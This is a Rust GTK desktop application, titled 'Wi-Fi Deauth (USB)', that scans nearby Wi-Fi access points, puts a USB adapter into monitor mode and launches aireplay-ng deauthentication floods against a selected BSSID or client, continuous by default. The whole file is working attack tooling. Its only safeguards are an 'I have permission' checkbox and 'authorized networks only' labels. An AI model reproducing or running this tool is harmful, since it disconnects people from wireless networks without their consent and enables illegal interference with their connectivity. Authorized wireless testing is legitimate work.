use glib::clone;
use gtk::prelude::*;
use gtk::gdk;
use gtk::{
    Application, ApplicationWindow, Box as GtkBox, Button, CellRendererText, CheckButton,
    ComboBoxText, Entry, Label, ListStore, Orientation, ScrolledWindow, TreeView, TreeViewColumn,
};
use std::cell::RefCell;
use std::io::{BufRead, BufReader};
use std::process::{Child, Command, Stdio};
use std::rc::Rc;
use std::sync::{Arc, Mutex};
use std::thread;
use std::time::Duration;

#[derive(Clone, Debug)]
struct ApRow { in_use:String, ssid:String, bssid:String, chan:String, signal:String, security:String }

struct AppState {
    iface: String,
    monitor_iface: Option<String>,
    original_type: Option<String>,
    nm_managed_changed: bool,
    deauth_child: Option<Child>,
    log: Arc<Mutex<Vec<String>>>,
}
impl Default for AppState {
    fn default() -> Self { Self{ iface:String::new(), monitor_iface:None, original_type:None, nm_managed_changed:false, deauth_child:None, log:Arc::new(Mutex::new(Vec::new())) } }
}

fn push_log(log: &Arc<Mutex<Vec<String>>>, msg: impl Into<String>) {
    let mut g = log.lock().unwrap();
    g.push(msg.into());
    if g.len() > 400 { let drain = g.len()-400; g.drain(0..drain); }
}
fn log_text(log: &Arc<Mutex<Vec<String>>>) -> String { log.lock().unwrap().join("\n") }

fn sh(cmd: &str, args: &[&str]) -> Result<String,String> {
    let out = Command::new(cmd).args(args).output().map_err(|e| format!("{cmd}: {e}"))?;
    let mut s = String::from_utf8_lossy(&out.stdout).to_string();
    let e = String::from_utf8_lossy(&out.stderr).to_string();
    if !e.trim().is_empty() { if !s.is_empty() && !s.ends_with('\n') { s.push('\n'); } s.push_str(&e); }
    if out.status.success() { Ok(s) } else { Err(format!("{cmd} {:?} failed: {}", args, s.trim())) }
}

extern "C" { fn geteuid() -> u32; }
fn is_root() -> bool { unsafe { geteuid() == 0 } }

fn list_usb_wifi_ifaces() -> Vec<String> {
    let mut out: Vec<(String,bool)> = Vec::new();
    let iw = match sh("iw", &["dev"]) { Ok(v)=>v, Err(_)=>return vec![] };
    for line in iw.lines() {
        let l=line.trim();
        if let Some(name)=l.strip_prefix("Interface ") {
            let iface=name.trim().to_string();
            if iface.is_empty() || ["wlan0","ap0","p2p0","lo"].contains(&iface.as_str()) { continue; }
            let mut is_usb=false;
            if let Ok(link)=std::fs::read_link(format!("/sys/class/net/{iface}/device")) {
                if link.to_string_lossy().to_lowercase().contains("usb") { is_usb=true; }
            }
            if !out.iter().any(|(n,_)| n==&iface) { out.push((iface,is_usb)); }
        }
    }
    out.sort_by(|a,b| b.1.cmp(&a.1).then(a.0.cmp(&b.0)));
    out.into_iter().map(|(n,_)|n).collect()
}

fn parse_iw_scan(text:&str)->Vec<ApRow>{
    let mut rows: Vec<ApRow> = Vec::new();
    let mut cur = ApRow{ in_use:String::new(), ssid:String::new(), bssid:String::new(), chan:String::new(), signal:String::new(), security:String::new() };
    let mut has=false;
    let flush = |rows:&mut Vec<ApRow>, cur:&mut ApRow, has:&mut bool| {
        if *has && !cur.bssid.is_empty() {
            if cur.ssid.is_empty() { cur.ssid = "<hidden>".to_string(); }
            if !rows.iter().any(|r| r.bssid.eq_ignore_ascii_case(&cur.bssid)) { rows.push(cur.clone()); }
        }
        *cur = ApRow{ in_use:String::new(), ssid:String::new(), bssid:String::new(), chan:String::new(), signal:String::new(), security:String::new() };
        *has=false;
    };
    for line in text.lines() {
        let l = line.trim();
        if let Some(rest)=l.strip_prefix("BSS ") {
            flush(&mut rows, &mut cur, &mut has);
            has=true;
            let bssid = rest.split('(').next().unwrap_or("").trim().to_string();
            cur.bssid = bssid.to_lowercase();
            continue;
        }
        if !has { continue; }
        if let Some(v)=l.strip_prefix("SSID: ") { cur.ssid = v.trim().to_string(); }
        else if l == "SSID:" { cur.ssid.clear(); }
        else if let Some(v)=l.strip_prefix("signal: ") { cur.signal = v.split_whitespace().next().unwrap_or("").trim().to_string(); }
        else if let Some(v)=l.strip_prefix("DS Parameter set: channel ") { cur.chan = v.trim().to_string(); }
        else if l.starts_with("freq: ") && cur.chan.is_empty() {
            if let Ok(freq)=l[6..].trim().parse::<i32>() { cur.chan = freq_to_chan(freq).map(|c| c.to_string()).unwrap_or_default(); }
        }
        else if l.starts_with("RSN:") || l.starts_with("WPA:") {
            if cur.security.is_empty() { cur.security = if l.starts_with("RSN:") { "WPA2/WPA3".to_string() } else { "WPA".to_string() }; }
        }
        else if l.starts_with("capability:") && l.contains("Privacy") && cur.security.is_empty() { cur.security="WEP/Protected".to_string(); }
    }
    flush(&mut rows, &mut cur, &mut has);
    rows.sort_by(|a,b| {
        let sa=a.signal.parse::<f32>().unwrap_or(-999.0);
        let sb=b.signal.parse::<f32>().unwrap_or(-999.0);
        sb.partial_cmp(&sa).unwrap_or(std::cmp::Ordering::Equal)
    });
    rows
}
fn freq_to_chan(freq:i32)->Option<i32>{
    if freq==2484 { return Some(14); }
    if (2412..=2472).contains(&freq) { return Some((freq-2407)/5); }
    if (5000..=5900).contains(&freq) { return Some((freq-5000)/5); }
    None
}
fn iface_exists(iface:&str)->bool{ std::path::Path::new(&format!("/sys/class/net/{iface}")).exists() }
fn get_iface_type(iface:&str)->Option<String>{ let out=sh("iw",&["dev",iface,"info"]).ok()?; for l in out.lines(){ let l=l.trim(); if let Some(t)=l.strip_prefix("type ") { return Some(t.trim().to_string()); } } None }

fn set_monitor_mode(iface:&str, log:&Arc<Mutex<Vec<String>>>)->Result<String,String>{
    push_log(log, format!("[*] setting {iface} to monitor mode (USB only)"));
    sh("ip",&["link","set",iface,"down"]).map(|s| push_log(log, format!("[ip] {s}")))?;
    if let Err(e)=sh("iw",&["dev",iface,"set","type","monitor"]) { let _=sh("ip",&["link","set",iface,"up"]); return Err(e); }
    sh("ip",&["link","set",iface,"up"]).map(|s| push_log(log, format!("[ip] {s}")))?;
    Ok(iface.to_string())
}
fn set_managed_mode(iface:&str, log:&Arc<Mutex<Vec<String>>>)->Result<(),String>{
    push_log(log, format!("[*] restoring {iface} to managed mode"));
    let _=sh("ip",&["link","set",iface,"down"]);
    match sh("iw",&["dev",iface,"set","type","managed"]) { Ok(s)=>push_log(log,format!("[iw] {s}")), Err(e)=>push_log(log,format!("[!] managed restore warning: {e}")) }
    let _=sh("ip",&["link","set",iface,"up"]);
    Ok(())
}
fn set_channel(iface:&str, channel:&str, log:&Arc<Mutex<Vec<String>>>)->Result<(),String>{
    if channel.trim().is_empty() { return Ok(()); }
    if !channel.chars().all(|c| c.is_ascii_digit()) { return Err("Invalid channel".into()); }
    match sh("iw",&["dev",iface,"set","channel",channel]) { Ok(s)=>push_log(log,format!("[iw] channel {channel}: {s}")), Err(e)=>push_log(log,format!("[!] channel set warning: {e}")) }
    Ok(())
}
fn valid_mac(s:&str)->bool{ let p:Vec<&str>=s.split(':').collect(); p.len()==6 && p.iter().all(|x| x.len()==2 && x.chars().all(|c| c.is_ascii_hexdigit())) }

fn start_deauth(state:&mut AppState, iface:&str,bssid:&str,client:&str,channel:&str,continuous:bool,count:&str)->Result<(),String>{
    if !iface_exists(iface) { return Err(format!("Interface {iface} not found")); }
    if ["wlan0","ap0","p2p0"].contains(&iface) { return Err("Refusing to use internal interface".into()); }
    if !valid_mac(bssid) { return Err("Invalid BSSID".into()); }
    if !client.is_empty() && !valid_mac(client) { return Err("Invalid client MAC".into()); }
    let cur_type=get_iface_type(iface).unwrap_or_default();
    if cur_type!="monitor" { state.original_type=Some(cur_type); let mon=set_monitor_mode(iface,&state.log)?; state.monitor_iface=Some(mon); state.nm_managed_changed=true; }
    else { state.monitor_iface=Some(iface.to_string()); }
    let mon_iface=state.monitor_iface.clone().unwrap();
    set_channel(&mon_iface, channel, &state.log)?;
    let mut args:Vec<String>=Vec::new();
    args.push("--deauth".into());
    if continuous { args.push("0".into()); } else { let n=count.trim(); if n.is_empty()||!n.chars().all(|c|c.is_ascii_digit()){ return Err("Invalid deauth count".into()); } args.push(n.to_string()); }
    args.push("-a".into()); args.push(bssid.to_string());
    if !client.is_empty(){ args.push("-c".into()); args.push(client.to_string()); }
    // aireplay-ng on nl80211/mac80211 often reports channel -1; we set channel via iw.
    args.push("--ignore-negative-one".into());
    args.push(mon_iface.clone());
    push_log(&state.log, format!("[*] exec: aireplay-ng {}", args.join(" ")));
    let mut cmd=Command::new("aireplay-ng"); cmd.args(&args).stdout(Stdio::piped()).stderr(Stdio::piped());
    let mut child=cmd.spawn().map_err(|e| format!("failed to start aireplay-ng: {e}"))?;
    let stdout=child.stdout.take(); let stderr=child.stderr.take();
    let log=state.log.clone(); if let Some(out)=stdout { thread::spawn(move||{ for line in BufReader::new(out).lines().flatten(){ push_log(&log, format!("[aireplay] {line}")); } }); }
    let log2=state.log.clone(); if let Some(err)=stderr { thread::spawn(move||{ for line in BufReader::new(err).lines().flatten(){ push_log(&log2, format!("[aireplay] {line}")); } }); }
    state.deauth_child=Some(child);
    Ok(())
}
fn stop_deauth(state:&mut AppState){ if let Some(mut child)=state.deauth_child.take(){ push_log(&state.log,"[*] stopping deauth process"); let _=child.kill(); let _=child.wait(); push_log(&state.log,"[*] deauth stopped"); } }
fn restore_iface(state:&mut AppState){ stop_deauth(state); let iface=if !state.iface.is_empty(){ state.iface.clone() } else { return; }; if ["wlan0","ap0","p2p0"].contains(&iface.as_str()) { return; } if state.nm_managed_changed || get_iface_type(&iface).as_deref()==Some("monitor") { let _=set_managed_mode(&iface,&state.log); } state.monitor_iface=None; state.nm_managed_changed=false; }

fn scan_aps(iface:&str, log:&Arc<Mutex<Vec<String>>>)->Result<Vec<ApRow>,String>{
    if !iface_exists(iface) { return Err(format!("Interface {iface} not found")); }
    if ["wlan0","ap0","p2p0"].contains(&iface) { return Err("Refusing to scan internal interface".into()); }
    let cur=get_iface_type(iface).unwrap_or_default();
    if cur=="monitor" { return Err("Interface is in monitor mode. Restore to managed before scanning.".into()); }
    push_log(log, format!("[*] scanning on {iface} (iw)..."));
    let _=sh("ip",&["link","set",iface,"up"]);
    let out=sh("iw",&["dev",iface,"scan"])?;
    let rows=parse_iw_scan(&out);
    push_log(log, format!("[*] scan found {} APs", rows.len()));
    Ok(rows)
}

fn iface_is_up(iface:&str)->bool {
    // Use admin flags (IFF_UP) rather than operstate; wifi can be admin-up but operstate down/dormant.
    if let Ok(s)=std::fs::read_to_string(format!("/sys/class/net/{iface}/flags")) {
        let t=s.trim();
        let v = if let Some(hex)=t.strip_prefix("0x") { u32::from_str_radix(hex,16).ok() } else { t.parse::<u32>().ok() };
        if let Some(flags)=v { return (flags & 0x1) != 0; }
    }
    std::fs::read_to_string(format!("/sys/class/net/{iface}/operstate"))
        .map(|s| { let t=s.trim().to_lowercase(); t=="up" || t=="unknown" })
        .unwrap_or(false)
}

fn bring_iface_up(iface:&str, log:&Arc<Mutex<Vec<String>>>)->Result<String,String> {
    if !iface_exists(iface) { return Err(format!("Interface {iface} not found")); }
    if ["wlan0","ap0","p2p0"].contains(&iface) { return Err("Refusing to manage internal interface".into()); }
    let out = sh("ip",&["link","set",iface,"up"])?;
    push_log(log, format!("[ip] up {iface}: {}", out.trim()));
    let st = sh("ip",&["-br","link","show","dev",iface]).unwrap_or_else(|_| "ok".to_string());
    Ok(st.trim().to_string())
}

fn bring_iface_down(iface:&str, log:&Arc<Mutex<Vec<String>>>)->Result<String,String> {
    if !iface_exists(iface) { return Err(format!("Interface {iface} not found")); }
    if ["wlan0","ap0","p2p0"].contains(&iface) { return Err("Refusing to manage internal interface".into()); }
    let out = sh("ip",&["link","set",iface,"down"])?;
    push_log(log, format!("[ip] down {iface}: {}", out.trim()));
    let st = sh("ip",&["-br","link","show","dev",iface]).unwrap_or_else(|_| "ok".to_string());
    Ok(st.trim().to_string())
}

fn main(){ let app=Application::builder().application_id("org.blossom.wifi-deauth-rs").build(); app.connect_activate(build_ui); app.run(); }

fn build_ui(app:&Application){
    let state=Rc::new(RefCell::new(AppState::default()));
    let selected_bssid=Rc::new(RefCell::new(String::new()));
    let selected_chan=Rc::new(RefCell::new(String::new()));
    let selected_ssid=Rc::new(RefCell::new(String::new()));
    let last_log_len: Rc<RefCell<usize>> = Rc::new(RefCell::new(usize::MAX));

    let win=ApplicationWindow::builder().application(app).title("Wi-Fi Deauth").default_width(360).default_height(600).build();
    win.set_resizable(true);

    // Styling
    let provider = gtk::CssProvider::new();
    let _ = provider.load_from_data(br#"
        window { background: #101418; color: #e6edf3; }
        label { color: #e6edf3; }
        entry, textview, treeview { background: #182028; color: #e6edf3; border-radius: 6px; }
        button { background: #223040; color: #e6edf3; border-radius: 8px; padding: 6px 8px; border: 1px solid #33475d; }
        button:hover { background: #2d4258; }
        button:disabled { color: #7a8794; background: #171d24; border-color: #28313b; }
        .title { font-size: 18px; font-weight: 700; color: #7dd3fc; }
        .subtle { color: #9fb0c0; font-size: 11px; }
        .danger { background: #6b1f2a; border-color: #a33a4a; }
        .ok { background: #1f5a3a; border-color: #2f8a5a; }
        .warnbtn { background: #5a4a1f; border-color: #8a7430; }
        .card { background: #151b22; border: 1px solid #2a3642; border-radius: 10px; padding: 6px; }
    "#);
    if let Some(screen) = gdk::Screen::default() {
        gtk::StyleContext::add_provider_for_screen(&screen, &provider, gtk::STYLE_PROVIDER_PRIORITY_APPLICATION);
    }

    let outer=ScrolledWindow::builder().hexpand(true).vexpand(true).build();
    outer.set_policy(gtk::PolicyType::Automatic, gtk::PolicyType::Automatic);
    let root=GtkBox::new(Orientation::Vertical,8); root.set_margin_top(10); root.set_margin_bottom(10); root.set_margin_start(10); root.set_margin_end(10);

    let title=Label::new(Some("Wi-Fi Deauth (USB)"));
    title.set_xalign(0.0); title.style_context().add_class("title"); root.add(&title);
    let warning=Label::new(Some("Authorized networks only. USB adapter only (wlan0 blocked). Uses iw/aireplay-ng."));
    warning.set_xalign(0.0); warning.set_line_wrap(true); warning.set_max_width_chars(30); warning.style_context().add_class("subtle"); root.add(&warning);

    let iface_box=GtkBox::new(Orientation::Vertical,6); iface_box.style_context().add_class("card");
    let row1=GtkBox::new(Orientation::Horizontal,6);
    let l1=Label::new(Some("Interface")); l1.set_xalign(0.0); row1.add(&l1);
    let iface_combo=ComboBoxText::new(); iface_combo.set_hexpand(true); row1.add(&iface_combo);
    iface_box.add(&row1);
    let row1b=GtkBox::new(Orientation::Horizontal,6);
    let refresh_ifaces=Button::with_label("Refresh"); let up_btn=Button::with_label("Bring Up");
    let scan_btn=Button::with_label("Scan (iw)"); let restore_btn=Button::with_label("Restore");
    up_btn.style_context().add_class("ok");
    scan_btn.style_context().add_class("warnbtn");
    restore_btn.style_context().add_class("warnbtn");
    row1b.pack_start(&refresh_ifaces, true, true, 0); row1b.pack_start(&up_btn, true, true, 0); row1b.pack_start(&scan_btn, true, true, 0); row1b.pack_start(&restore_btn, true, true, 0);
    iface_box.add(&row1b);
    root.add(&iface_box);

    let list_box=GtkBox::new(Orientation::Vertical,4); list_box.style_context().add_class("card");
    let list_lbl=Label::new(Some("Nearby APs (select row to fill target)")); list_lbl.set_xalign(0.0); list_lbl.style_context().add_class("subtle"); list_box.add(&list_lbl);
    let store=ListStore::new(&[String::static_type(),String::static_type(),String::static_type(),String::static_type(),String::static_type(),String::static_type()]);
    let tree=TreeView::with_model(&store); tree.set_headers_visible(true);
    for (i,title) in ["*","SSID","BSSID","CH","Signal","Security"].iter().enumerate() {
        let col=TreeViewColumn::new(); col.set_title(title); let cell=CellRendererText::new(); CellLayoutExt::pack_start(&col,&cell,true); CellLayoutExt::add_attribute(&col,&cell,"text",i as i32); col.set_resizable(true); tree.append_column(&col);
    }
    let scroll=ScrolledWindow::builder().min_content_height(140).hexpand(true).build(); scroll.set_policy(gtk::PolicyType::Automatic, gtk::PolicyType::Automatic); scroll.add(&tree); list_box.add(&scroll);
    root.add(&list_box);

    let tgt_box=GtkBox::new(Orientation::Vertical,6); tgt_box.style_context().add_class("card");
    let row2=GtkBox::new(Orientation::Horizontal,6);
    let l2=Label::new(Some("BSSID")); l2.set_xalign(0.0); row2.add(&l2); let bssid_entry=Entry::new(); bssid_entry.set_placeholder_text(Some("AA:BB:CC:DD:EE:FF")); bssid_entry.set_hexpand(true); row2.add(&bssid_entry);
    row2.add(&Label::new(Some("CH"))); let chan_entry=Entry::new(); chan_entry.set_width_chars(4); row2.add(&chan_entry);
    tgt_box.add(&row2);
    let row2b=GtkBox::new(Orientation::Horizontal,6);
    row2b.add(&Label::new(Some("Client"))); let client_entry=Entry::new(); client_entry.set_placeholder_text(Some("optional MAC, blank=broadcast")); client_entry.set_hexpand(true); row2b.add(&client_entry);
    tgt_box.add(&row2b);
    let row3=GtkBox::new(Orientation::Horizontal,6);
    row3.add(&Label::new(Some("Count"))); let count_entry=Entry::new(); count_entry.set_text("0"); count_entry.set_width_chars(4); row3.add(&count_entry);
    let continuous=CheckButton::with_label("Continuous"); continuous.set_active(true); row3.add(&continuous);
    let confirm=CheckButton::with_label("I have permission"); confirm.set_halign(gtk::Align::Start); row3.add(&confirm);
    tgt_box.add(&row3);
    root.add(&tgt_box);

    let row4=GtkBox::new(Orientation::Horizontal,6);
    let start_btn=Button::with_label("Start"); let stop_btn=Button::with_label("Stop"); let quit_btn=Button::with_label("Quit");
    start_btn.style_context().add_class("ok");
    stop_btn.style_context().add_class("danger");
    row4.pack_start(&start_btn,true,true,0); row4.pack_start(&stop_btn,true,true,0); row4.pack_start(&quit_btn,true,true,0);
    root.add(&row4);
    let row5=GtkBox::new(Orientation::Horizontal,4);
    let status=Label::new(Some("Idle")); status.set_xalign(0.0); status.set_line_wrap(true); status.set_max_width_chars(34); status.set_hexpand(true); row5.add(&status);
    root.add(&row5);

    let log_box=GtkBox::new(Orientation::Vertical,4); log_box.style_context().add_class("card");
    let log_hdr=Label::new(Some("Log")); log_hdr.set_xalign(0.0); log_hdr.style_context().add_class("subtle"); log_box.add(&log_hdr);
    let log_view=gtk::TextView::new(); log_view.set_editable(false); log_view.set_monospace(true); log_view.set_cursor_visible(false);
    let log_scroll=ScrolledWindow::builder().min_content_height(110).hexpand(true).build(); log_scroll.set_policy(gtk::PolicyType::Automatic, gtk::PolicyType::Automatic); log_scroll.add(&log_view); log_box.add(&log_scroll);
    root.add(&log_box);
    outer.add(&root);
    win.add(&outer);

    let refresh_log={
        let log_view=log_view.clone(); let state=state.clone(); let last_log_len=last_log_len.clone();
        move || {
            let txt = log_text(&state.borrow().log);
            let len = txt.len();
            if *last_log_len.borrow() == len { return; }
            *last_log_len.borrow_mut() = len;
            let buf=log_view.buffer().unwrap();
            let adj = log_view.vadjustment().unwrap_or_else(|| log_scroll.vadjustment());
            let at_bottom = (adj.upper() - adj.page_size() - adj.value()) <= 20.0;
            buf.set_text(&txt);
            if at_bottom {
                let mut end=buf.end_iter();
                log_view.scroll_to_iter(&mut end,0.0,false,0.0,0.0);
            }
        }
    };

    let update_buttons = {
        let state=state.clone(); let start_btn=start_btn.clone(); let stop_btn=stop_btn.clone(); let up_btn=up_btn.clone(); let iface_combo=iface_combo.clone();
        move || {
            let running = state.borrow().deauth_child.is_some();
            start_btn.set_sensitive(!running);
            stop_btn.set_sensitive(running);
            if let Some(active)=iface_combo.active_text() {
                let iface=active.to_string();
                if !iface.starts_with("(no ") && iface_exists(&iface) {
                    if iface_is_up(&iface) { up_btn.set_label("Bring Down"); up_btn.style_context().remove_class("ok"); up_btn.style_context().add_class("warnbtn"); }
                    else { up_btn.set_label("Bring Up"); up_btn.style_context().remove_class("warnbtn"); up_btn.style_context().add_class("ok"); }
                } else { up_btn.set_label("Bring Up"); }
            }
        }
    };

    let populate_ifaces={ let iface_combo=iface_combo.clone(); let state=state.clone(); let status=status.clone(); move || {
        iface_combo.remove_all();
        let ifaces=list_usb_wifi_ifaces();
        if ifaces.is_empty(){ iface_combo.append_text("(no USB Wi-Fi found)"); iface_combo.set_active(Some(0)); status.set_text("No USB Wi-Fi interface found. Plug in adapter."); }
        else { for i in &ifaces { iface_combo.append_text(i); } iface_combo.set_active(Some(0)); status.set_text("Select USB interface, then Bring Up / Scan."); }
        if let Some(active)=iface_combo.active_text(){ let s=active.to_string(); if !s.starts_with("(no ") { state.borrow_mut().iface=s; } }
    }};
    populate_ifaces();
    update_buttons();

    refresh_ifaces.connect_clicked(clone!(@strong populate_ifaces, @strong update_buttons => move |_| { populate_ifaces(); update_buttons(); }));
    iface_combo.connect_changed(clone!(@strong state, @strong status, @strong update_buttons => move |c| { if let Some(active)=c.active_text(){ let s=active.to_string(); if !s.starts_with("(no ") { state.borrow_mut().iface=s.clone(); status.set_text(&format!("Interface: {}", s)); } } update_buttons(); }));

    up_btn.connect_clicked(clone!(@strong state, @strong iface_combo, @strong status, @strong refresh_log, @strong update_buttons => move |_| {
        let Some(active)=iface_combo.active_text() else { return; }; let iface=active.to_string();
        if iface.starts_with("(no ") { status.set_text("No USB Wi-Fi interface."); return; }
        state.borrow_mut().iface=iface.clone();
        let log=state.borrow().log.clone();
        let res = if iface_is_up(&iface) { bring_iface_down(&iface,&log) } else { bring_iface_up(&iface,&log) };
        match res {
            Ok(st)=> status.set_text(&format!("Interface: {}", st)),
            Err(e)=> { push_log(&log, format!("[!] {e}")); status.set_text("Failed to toggle interface (see log)."); }
        }
        update_buttons();
        refresh_log();
    }));

    scan_btn.connect_clicked(clone!(@strong state, @strong store, @strong status, @strong iface_combo, @strong refresh_log => move |_| {
        let Some(active)=iface_combo.active_text() else { return; }; let iface=active.to_string();
        if iface.starts_with("(no ") { status.set_text("No USB Wi-Fi interface."); return; }
        state.borrow_mut().iface=iface.clone(); status.set_text("Scanning (iw)...");
        let log=state.borrow().log.clone();
        match scan_aps(&iface,&log) { Ok(rows)=>{ store.clear(); for r in &rows { store.insert_with_values(None,&[(0,&r.in_use),(1,&r.ssid),(2,&r.bssid),(3,&r.chan),(4,&r.signal),(5,&r.security)]); } status.set_text(&format!("Scan done: {} AP(s)", rows.len())); }, Err(e)=>{ push_log(&log, format!("[!] {e}")); status.set_text("Scan failed (see log)."); } }
        refresh_log();
    }));

    let sel=tree.selection();
    sel.connect_changed(clone!(@strong selected_bssid, @strong selected_chan, @strong selected_ssid, @strong status, @strong bssid_entry, @strong chan_entry => move |sel| {
        if let Some((model,iter))=sel.selected() {
            let ssid:String=model.value(&iter,1).get().unwrap_or_default();
            let bssid:String=model.value(&iter,2).get().unwrap_or_default();
            let chan:String=model.value(&iter,3).get().unwrap_or_default();
            *selected_ssid.borrow_mut()=ssid.clone(); *selected_bssid.borrow_mut()=bssid.clone(); *selected_chan.borrow_mut()=chan.clone();
            bssid_entry.set_text(&bssid); chan_entry.set_text(&chan);
            status.set_text(&format!("Target: {} ({}) ch {}", ssid, bssid, chan));
        }
    }));

    start_btn.connect_clicked(clone!(@strong state, @strong selected_ssid, @strong iface_combo, @strong bssid_entry, @strong chan_entry, @strong client_entry, @strong count_entry, @strong continuous, @strong confirm, @strong status, @strong refresh_log, @strong update_buttons => move |_| {
        if !is_root() { status.set_text("Run as root (use launcher/doas)."); push_log(&state.borrow().log,"[!] must run as root"); refresh_log(); return; }
        if state.borrow().deauth_child.is_some() { status.set_text("Deauth already running."); update_buttons(); return; }
        if !confirm.is_active() { status.set_text("Confirm permission first."); return; }
        let Some(active)=iface_combo.active_text() else { status.set_text("No interface."); return; };
        let iface=active.to_string();
        if iface.starts_with("(no ") || ["wlan0","ap0","p2p0"].contains(&iface.as_str()) { status.set_text("Select a USB Wi-Fi interface (wlan0 blocked)."); return; }
        let bssid=bssid_entry.text().to_string().trim().to_string();
        let chan=chan_entry.text().to_string().trim().to_string();
        let ssid=selected_ssid.borrow().clone();
        let client=client_entry.text().to_string().trim().to_string();
        let count=count_entry.text().to_string(); let cont=continuous.is_active();
        if bssid.is_empty() { status.set_text("Enter/select target BSSID."); return; }
        status.set_text(&format!("Starting deauth on {} -> {} {} ...", iface, ssid, bssid));
        let mut st=state.borrow_mut(); st.iface=iface.clone();
        let res=start_deauth(&mut st, &iface, &bssid, &client, &chan, cont, &count);
        match res { Ok(_)=>status.set_text("Deauth running."), Err(e)=>{ push_log(&st.log, format!("[!] {e}")); status.set_text("Failed to start (see log)."); } }
        drop(st); update_buttons(); refresh_log();
    }));

    stop_btn.connect_clicked(clone!(@strong state, @strong status, @strong refresh_log, @strong update_buttons => move |_| { let mut st=state.borrow_mut(); stop_deauth(&mut st); status.set_text("Stopped (use Restore to return to managed)."); drop(st); update_buttons(); refresh_log(); }));
    restore_btn.connect_clicked(clone!(@strong state, @strong status, @strong iface_combo, @strong refresh_log, @strong update_buttons => move |_| { if let Some(active)=iface_combo.active_text(){ let s=active.to_string(); if !s.starts_with("(no ") { state.borrow_mut().iface=s; } } let mut st=state.borrow_mut(); restore_iface(&mut st); status.set_text("Restore requested."); drop(st); update_buttons(); refresh_log(); }));
    quit_btn.connect_clicked(clone!(@strong state, @strong win => move |_| { let mut st=state.borrow_mut(); restore_iface(&mut st); drop(st); win.close(); }));

    let state_tick=state.clone(); let status_tick=status.clone(); let refresh_tick=refresh_log.clone(); let update_buttons_tick=update_buttons.clone();
    glib::timeout_add_local(Duration::from_millis(700), move || {
        let mut st=state_tick.borrow_mut();
        if let Some(child)=st.deauth_child.as_mut() { match child.try_wait() { Ok(Some(es))=>{ push_log(&st.log, format!("[*] aireplay exited: {es}")); st.deauth_child=None; status_tick.set_text("Deauth process exited (see log)."); }, Ok(None)=>{}, Err(e)=>{ push_log(&st.log, format!("[!] wait error: {e}")); st.deauth_child=None; } } }
        drop(st); update_buttons_tick(); refresh_tick(); glib::ControlFlow::Continue
    });

    win.connect_delete_event(clone!(@strong state => move |_, _| { let mut st=state.borrow_mut(); restore_iface(&mut st); glib::Propagation::Proceed }));
    if !is_root() { push_log(&state.borrow().log, "[!] Not running as root. Use: doas /usr/local/bin/wifi-deauth-rs"); }
    push_log(&state.borrow().log, "[*] Ready. USB Wi-Fi adapter only. Internal wlan0/ap0/p2p0 blocked.".to_string());
    push_log(&state.borrow().log, "[*] Scan uses iw. Use only on authorized networks.".to_string());
    refresh_log();
    win.show_all();
}
